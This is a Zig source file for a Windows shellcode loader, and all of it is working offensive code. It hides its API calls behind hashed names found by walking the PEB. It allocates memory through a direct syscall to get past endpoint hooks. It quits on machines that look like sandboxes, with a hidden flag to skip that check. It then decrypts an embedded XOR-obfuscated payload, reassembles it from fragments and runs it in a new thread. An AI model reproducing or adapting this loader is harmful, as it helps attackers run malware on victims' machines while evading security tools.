const std = @import("std");
const builtin = @import("builtin");
const windows = std.os.windows;
const WINAPI = std.builtin.CallingConvention.winapi;

// ===================================================================
// Silent Panic & Debug Stripping
// ===================================================================
pub fn panic(msg: []const u8, error_return_trace: ?*std.builtin.StackTrace, ret_addr: ?usize) noreturn {
    _ = msg;
    _ = error_return_trace;
    _ = ret_addr;
    const ExitProcess = struct {
        extern "kernel32" fn ExitProcess(u32) callconv(WINAPI) noreturn;
    }.ExitProcess;
    ExitProcess(1);
}

const is_debug = builtin.mode == .Debug;
fn dbg(comptime fmt: []const u8, args: anytype) void {
    if (comptime is_debug) {
        std.debug.print("[*] Debug: " ++ fmt ++ "\n", args);
    }
}

// ===================================================================
// API Hashing
// ===================================================================
fn additiveHash(name: []const u8) u32 {
    var h: u32 = 0x1F2E3D4C;
    for (name) |b| {
        h = h +% @as(u32, b);
        h = h *% 0x1003F;
        h ^= h >> 11;
    }
    return h;
}

fn additiveHashCI16(name: []const u16) u32 {
    var h: u32 = 0x1F2E3D4C;
    for (name) |ch| {
        const c = if (ch >= 'A' and ch <= 'Z') ch + 32 else ch;
        h = h +% @as(u32, @truncate(c));
        h = h *% 0x1003F;
        h ^= h >> 11;
    }
    return h;
}

const H_KERNEL32 = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("kernel32.dll"));
const H_SHELL32 = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("shell32.dll"));
const H_NTDLL = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("ntdll.dll"));

const H_VIRTUALALLOC = additiveHash("VirtualAlloc");
const H_VIRTUALPROTECT = additiveHash("VirtualProtect");
const H_CREATETHREAD = additiveHash("CreateThread");
const H_WAITFORSINGLEOBJECT = additiveHash("WaitForSingleObject");
const H_CLOSEHANDLE = additiveHash("CloseHandle");
const H_GETCOMMANDLINEW = additiveHash("GetCommandLineW");
const H_COMMANDLINETOARGVW = additiveHash("CommandLineToArgvW");
const H_LOCALFREE = additiveHash("LocalFree");
const H_GETSYSTEMINFO = additiveHash("GetSystemInfo");
const H_GLOBALMEMORYSTATUSEX = additiveHash("GlobalMemoryStatusEx");
const H_GETDISKFREESPACEEXW = additiveHash("GetDiskFreeSpaceExW");
const H_GETTICKCOUNT64 = additiveHash("GetTickCount64");
const H_NTALLOCATEVIRTUALMEMORY = additiveHash("NtAllocateVirtualMemory");

// ===================================================================
// Windows Structures (Precise)
// ===================================================================
const SYSTEM_INFO = extern struct { wProcessorArchitecture: u16, wReserved: u16, dwPageSize: u32, lpMinimumApplicationAddress: ?*anyopaque, lpMaximumApplicationAddress: ?*anyopaque, dwActiveProcessorMask: usize, dwNumberOfProcessors: u32, dwProcessorType: u32, dwAllocationGranularity: u32, wProcessorLevel: u16, wProcessorRevision: u16 };
const MEMORYSTATUSEX = extern struct { dwLength: u32, dwMemoryLoad: u32, ullTotalPhys: u64, ullAvailPhys: u64, ullTotalPageFile: u64, ullAvailPageFile: u64, ullTotalVirtual: u64, ullAvailVirtual: u64, ullAvailExtendedVirtual: u64 };
const LIST_ENTRY = extern struct { Flink: *LIST_ENTRY, Blink: *LIST_ENTRY };
const UNICODE_STRING = extern struct { Length: u16, MaximumLength: u16, Buffer: [*:0]const u16 };
const PEB_LDR_DATA = extern struct { Length: u32, Initialized: u32, SsHandle: ?*anyopaque, InLoadOrderModuleList: LIST_ENTRY, InMemoryOrderModuleList: LIST_ENTRY, InInitializationOrderModuleList: LIST_ENTRY };
const LDR_DATA_TABLE_ENTRY = extern struct { InLoadOrderLinks: LIST_ENTRY, InMemoryOrderLinks: LIST_ENTRY, InInitializationOrderLinks: LIST_ENTRY, DllBase: ?*anyopaque, EntryPoint: ?*anyopaque, SizeOfImage: u32, FullDllName: UNICODE_STRING, BaseDllName: UNICODE_STRING, Flags: u32 };
const PEB = extern struct { InheritedAddressSpace: u8, ReadImageFileExecOptions: u8, BeingDebugged: u8, BitField: u8, Reserved1: u32, Mutant: ?*anyopaque, ImageBaseAddress: ?*anyopaque, Ldr: *PEB_LDR_DATA, ProcessParameters: ?*anyopaque };
const IMAGE_DOS_HEADER = extern struct { e_magic: u16, e_cblp: u16, e_cp: u16, e_crlc: u16, e_cparhdr: u16, e_minalloc: u16, e_maxalloc: u16, e_ss: u16, e_sp: u16, e_csum: u16, e_ip: u16, e_cs: u16, e_lfarlc: u16, e_ovno: u16, e_res: [4]u16, e_oemid: u16, e_oeminfo: u16, e_res2: [10]u16, e_lfanew: i32 };
const IMAGE_DATA_DIRECTORY = extern struct { VirtualAddress: u32, Size: u32 };
const IMAGE_FILE_HEADER = extern struct { Machine: u16, NumberOfSections: u16, TimeDateStamp: u32, PointerToSymbolTable: u32, NumberOfSymbols: u32, SizeOfOptionalHeader: u16, Characteristics: u16 };
const IMAGE_OPTIONAL_HEADER64 = extern struct { Magic: u16, MajorLinkerVersion: u8, MinorLinkerVersion: u8, SizeOfCode: u32, SizeOfInitializedData: u32, SizeOfUninitializedData: u32, AddressOfEntryPoint: u32, BaseOfCode: u32, ImageBase: u64, SectionAlignment: u32, FileAlignment: u32, MajorOperatingSystemVersion: u16, MinorOperatingSystemVersion: u16, MajorImageVersion: u16, MinorImageVersion: u16, MajorSubsystemVersion: u16, MinorSubsystemVersion: u16, Win32VersionValue: u32, SizeOfImage: u32, SizeOfHeaders: u32, CheckSum: u32, Subsystem: u16, DllCharacteristics: u16, SizeOfStackReserve: u64, SizeOfStackCommit: u64, SizeOfHeapReserve: u64, SizeOfHeapCommit: u64, LoaderFlags: u32, NumberOfRvaAndSizes: u32, DataDirectory: [16]IMAGE_DATA_DIRECTORY };
const IMAGE_NT_HEADERS64 = extern struct { Signature: u32, FileHeader: IMAGE_FILE_HEADER, OptionalHeader: IMAGE_OPTIONAL_HEADER64 };
const IMAGE_EXPORT_DIRECTORY = extern struct { Characteristics: u32, TimeDateStamp: u32, MajorVersion: u16, MinorVersion: u16, Name: u32, Base: u32, NumberOfFunctions: u32, NumberOfNames: u32, AddressOfFunctions: u32, AddressOfNames: u32, AddressOfNameOrdinals: u32 };

const MEM_COMMIT = 0x1000;
const MEM_RESERVE = 0x2000;
const PAGE_READWRITE = 0x04;
const PAGE_EXECUTE_READ = 0x20;

// ===================================================================
// Low-Level Helpers
// ===================================================================
inline fn getPEB() *const PEB {
    return asm volatile ("mov %%gs:0x60, %[peb]"
        : [peb] "=r" (-> *const PEB),
    );
}

fn resolveAPI(dll_hash: u32, func_hash: u32) ?*anyopaque {
    const peb = getPEB();
    var current = peb.Ldr.InLoadOrderModuleList.Flink;
    while (@intFromPtr(current) != @intFromPtr(&peb.Ldr.InLoadOrderModuleList)) : (current = current.Flink) {
        const entry: *LDR_DATA_TABLE_ENTRY = @ptrCast(@alignCast(@as([*]u8, @ptrCast(current)) - @offsetOf(LDR_DATA_TABLE_ENTRY, "InLoadOrderLinks")));
        const dll_name = entry.BaseDllName.Buffer[0 .. entry.BaseDllName.Length / 2];
        if (additiveHashCI16(dll_name) == dll_hash) {
            const base = @intFromPtr(entry.DllBase);
            const dos = @as(*const IMAGE_DOS_HEADER, @ptrFromInt(base));
            const nt = @as(*const IMAGE_NT_HEADERS64, @ptrFromInt(base + @as(usize, @intCast(dos.e_lfanew))));
            const export_dir_rva = nt.OptionalHeader.DataDirectory[0].VirtualAddress;
            if (export_dir_rva == 0) continue;
            const export_dir = @as(*const IMAGE_EXPORT_DIRECTORY, @ptrFromInt(base + export_dir_rva));
            const name_rvas = @as([*]const u32, @ptrFromInt(base + export_dir.AddressOfNames));
            const func_rvas = @as([*]const u32, @ptrFromInt(base + export_dir.AddressOfFunctions));
            const ordinals = @as([*]const u16, @ptrFromInt(base + export_dir.AddressOfNameOrdinals));
            for (0..export_dir.NumberOfNames) |i| {
                const func_name = std.mem.span(@as([*:0]const u8, @ptrFromInt(base + name_rvas[i])));
                if (additiveHash(func_name) == func_hash) return @ptrFromInt(base + func_rvas[ordinals[i]]);
            }
        }
    }
    return null;
}

// Prototypes
const V_ALLOC = *const fn (?*anyopaque, usize, u32, u32) callconv(WINAPI) ?*anyopaque;
const V_PROT = *const fn (*anyopaque, usize, u32, *u32) callconv(WINAPI) i32;
const C_THREAD = *const fn (?*anyopaque, usize, *anyopaque, ?*anyopaque, u32, ?*u32) callconv(WINAPI) ?windows.HANDLE;
const W_OBJECT = *const fn (windows.HANDLE, u32) callconv(WINAPI) u32;
const C_HANDLE = *const fn (windows.HANDLE) callconv(WINAPI) i32;
const G_CMD = *const fn () callconv(WINAPI) [*:0]const u16;
const C_ARGV = *const fn ([*:0]const u16, *c_int) callconv(WINAPI) ?[*]?[*:0]const u16;
const L_FREE = *const fn (?*anyopaque) callconv(WINAPI) ?*anyopaque;
const G_S_INFO = *const fn (*SYSTEM_INFO) callconv(WINAPI) void;
const G_M_STAT = *const fn (*MEMORYSTATUSEX) callconv(WINAPI) i32;
const G_D_FREE = *const fn (?windows.LPCWSTR, ?*u64, ?*u64, ?*u64) callconv(WINAPI) i32;
const G_TICK = *const fn () callconv(WINAPI) u64;

noinline fn reassembleInto(obfuscated: []const u8, dest: []u8) void {
    const frag_size = 9;
    var i: usize = 0;
    while (i + frag_size <= obfuscated.len) : (i += frag_size) {
        const index = @as(u32, obfuscated[i + 4]) | (@as(u32, obfuscated[i + 5]) << 8) | (@as(u32, obfuscated[i + 6]) << 16) | (@as(u32, obfuscated[i + 7]) << 24);
        if (index < dest.len) dest[index] = obfuscated[i + 8];
    }
}

fn read_ssn(func: ?[*]const u8) ?u16 {
    const ptr = func orelse return null;
    // Check for standard syscall stub pattern:
    // mov r10, rcx
    // mov eax, <ssn>
    if (ptr[0] == 0x4C and ptr[1] == 0x8B and ptr[2] == 0xD1 and ptr[3] == 0xB8) {
        return @as(u16, @intCast(ptr[4])) | (@as(u16, @intCast(ptr[5])) << 8);
    } else {
        return null;
    }
}

fn syscall_Alloc(
    ssn: u16,
    process: ?*anyopaque,
    base: *?*anyopaque,
    zero_bits: usize,
    size: *usize,
    alloc_type: u32,
    protect: u32,
) i32 {
    return asm volatile (
        \\ subq $0x38, %%rsp
        \\ movq %[a5], 0x28(%%rsp)
        \\ movq %[a6], 0x30(%%rsp)
        \\ movq %%rcx, %%r10
        \\ syscall
        \\ addq $0x38, %%rsp
        : [ret] "={eax}" (-> i32),
        : [ssn] "{eax}" (@as(u32, ssn)),
          [rcx] "{rcx}" (@intFromPtr(process)),
          [rdx] "{rdx}" (@intFromPtr(base)),
          [r8] "{r8}" (zero_bits),
          [r9] "{r9}" (@intFromPtr(size)),
          [a5] "r" (@as(usize, alloc_type)),
          [a6] "r" (@as(usize, protect)),
        : .{ .r10 = true, .r11 = true, .memory = true });
}

pub fn main() void {
    dbg("Starting loader...", .{});
    var arena_impl = std.heap.ArenaAllocator.init(std.heap.page_allocator);
    defer arena_impl.deinit();
    const arena = arena_impl.allocator();

    const pLL: *const fn ([*:0]const u16) callconv(WINAPI) ?windows.HANDLE = @ptrCast(resolveAPI(H_KERNEL32, additiveHash("LoadLibraryW")) orelse {
        dbg("Failed to resolve LoadLibraryW", .{});
        return;
    });

    _ = pLL(std.unicode.utf8ToUtf16LeStringLiteral("shell32.dll"));
    _ = pLL(std.unicode.utf8ToUtf16LeStringLiteral("user32.dll"));
    dbg("Required DLLs loaded", .{});

    const pG_CMD: G_CMD = @ptrCast(resolveAPI(H_KERNEL32, H_GETCOMMANDLINEW) orelse return);
    const pC_ARGV: C_ARGV = @ptrCast(resolveAPI(H_SHELL32, H_COMMANDLINETOARGVW) orelse return);
    const pL_FREE: L_FREE = @ptrCast(resolveAPI(H_KERNEL32, H_LOCALFREE) orelse return);

    const cmd_line = pG_CMD();
    var argc: c_int = 0;
    const argv = pC_ARGV(cmd_line, &argc) orelse return;
    defer _ = pL_FREE(@ptrCast(argv));
    dbg("Number of arguments: {d}", .{argc});

    var skip_sandbox = false;
    for (0..@intCast(argc)) |i| {
        const arg = std.mem.span(argv[i].?);
        if (arg.len == 12 and arg[0] == '-' and arg[1] == '-' and arg[2] == 'n' and arg[5] == 's') skip_sandbox = true;
    }

    if (!skip_sandbox) {
        const pGSI: G_S_INFO = @ptrCast(resolveAPI(H_KERNEL32, H_GETSYSTEMINFO) orelse return);
        const pGMS: G_M_STAT = @ptrCast(resolveAPI(H_KERNEL32, H_GLOBALMEMORYSTATUSEX) orelse return);
        const pGDF: G_D_FREE = @ptrCast(resolveAPI(H_KERNEL32, H_GETDISKFREESPACEEXW) orelse return);
        const pGTC: G_TICK = @ptrCast(resolveAPI(H_KERNEL32, H_GETTICKCOUNT64) orelse return);

        var si: SYSTEM_INFO = undefined;
        pGSI(&si);
        if (si.dwNumberOfProcessors < 4) return;
        var ms: MEMORYSTATUSEX = undefined;
        ms.dwLength = @sizeOf(MEMORYSTATUSEX);
        if (pGMS(&ms) != 0 and ms.ullTotalPhys < 4 * 1024 * 1024 * 1024) return;
        var td: u64 = 0;
        if (pGDF(null, null, &td, null) != 0 and td < 60 * 1024 * 1024 * 1024) return;
        if (pGTC() < 30 * 60 * 1000) return;
    }

    const RAW_XOR_PAYLOAD = @embedFile("loader_xor.enc");
    const shellcode_len = RAW_XOR_PAYLOAD.len / 9;

    const pNtAlloc = resolveAPI(H_NTDLL, H_NTALLOCATEVIRTUALMEMORY) orelse {
        dbg("Failed to resolve NtAllocateVirtualMemory", .{});
        return;
    };
    const ssn_alloc = read_ssn(@ptrCast(pNtAlloc)) orelse {
        dbg("Failed to read SSN for NtAllocateVirtualMemory", .{});
        return;
    };
    dbg("NtAllocateVirtualMemory SSN: 0x{X}", .{ssn_alloc});

    var addr: ?*anyopaque = @ptrFromInt(0); // NtAllocateVirtualMemory expects *PVOID for BaseAddress. 0 means let OS choose.
    var size: usize = shellcode_len;
    // NtAllocateVirtualMemory(ProcessHandle, BaseAddress, ZeroBits, RegionSize, AllocationType, Protect)
    const status = syscall_Alloc(
        ssn_alloc,
        @as(?*anyopaque, @ptrFromInt(0xFFFFFFFFFFFFFFFF)), // Current process handle
        &addr,
        0,
        &size,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_READWRITE,
    );
    if (status != 0) {
        dbg("NtAllocateVirtualMemory failed with status: 0x{X}", .{@as(u32, @bitCast(status))});
        return;
    }
    dbg("Memory allocated at: {?p}", .{addr});
    const dest = @as([*]u8, @ptrCast(addr.?))[0..shellcode_len];

    const temp = arena.alloc(u8, RAW_XOR_PAYLOAD.len) catch return;
    const XOR_KEY = [_]u8{ 0xDE, 0xAD, 0xBE, 0xEF, 0x13, 0x37 };
    for (RAW_XOR_PAYLOAD, 0..) |b, i| temp[i] = b ^ XOR_KEY[i % XOR_KEY.len];
    reassembleInto(temp, dest);
    arena.free(temp);

    var lcg = @as(u32, 0x1337BEEF);
    for (dest, 0..) |b, i| {
        lcg = lcg *% 1103515245 +% 12345;
        dest[i] = b ^ @as(u8, @truncate(lcg));
    }
    dbg("Payload decrypted and reassembled", .{});
    if (comptime is_debug) {
        dbg("Shellcode prefix: {X} {X} {X} {X} {X} {X} {X} {X}", .{
            dest[0], dest[1], dest[2], dest[3],
            dest[4], dest[5], dest[6], dest[7],
        });
    }

    const pVP: V_PROT = @ptrCast(resolveAPI(H_KERNEL32, H_VIRTUALPROTECT) orelse return);
    var old: u32 = 0;
    const vp_status = pVP(addr.?, shellcode_len, PAGE_EXECUTE_READ, &old);
    if (vp_status == 0) {
        dbg("VirtualProtect failed", .{});
        return;
    }
    dbg("Memory protection changed to RX", .{});

    const pCT: C_THREAD = @ptrCast(resolveAPI(H_KERNEL32, H_CREATETHREAD) orelse return);
    if (pCT(null, 0, addr.?, null, 0, null)) |h| {
        dbg("Thread created, waiting...", .{});
        const pWF: W_OBJECT = @ptrCast(resolveAPI(H_KERNEL32, H_WAITFORSINGLEOBJECT) orelse return);
        const pCH: C_HANDLE = @ptrCast(resolveAPI(H_KERNEL32, H_CLOSEHANDLE) orelse return);
        _ = pWF(h, 0xFFFFFFFF);
        _ = pCH(h);
        dbg("Thread finished", .{});
    } else {
        dbg("CreateThread failed", .{});
    }
    @memset(dest, 0);
}
